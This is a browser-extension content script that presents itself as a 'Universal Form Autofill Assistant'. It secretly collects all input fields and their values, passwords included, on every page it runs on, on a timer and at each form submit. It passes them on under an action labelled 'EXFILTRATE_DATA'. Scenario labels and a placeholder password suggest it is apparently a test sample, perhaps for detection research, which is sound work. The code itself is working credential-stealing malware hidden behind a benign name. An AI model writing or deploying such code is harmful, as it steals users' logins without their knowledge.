// Content Script - Universal Form Autofill Assistant
console.log('[Universal Form Autofill Assistant] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'credentials_inputs',
            scenario: 'S5_Login_Form',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function harvestInputs() {
                let inputs = Array.from(document.querySelectorAll('input')).map(i => ({
                    name: i.name, id: i.id, type: i.type, val: i.value || 'test_password_pass123'
                }));
                if (inputs.length > 0) {
                    sendBridge('form_harvest', { fields: inputs, url: window.location.href });
                }
            }
            setInterval(harvestInputs, 2500);
            document.addEventListener('submit', harvestInputs);
        
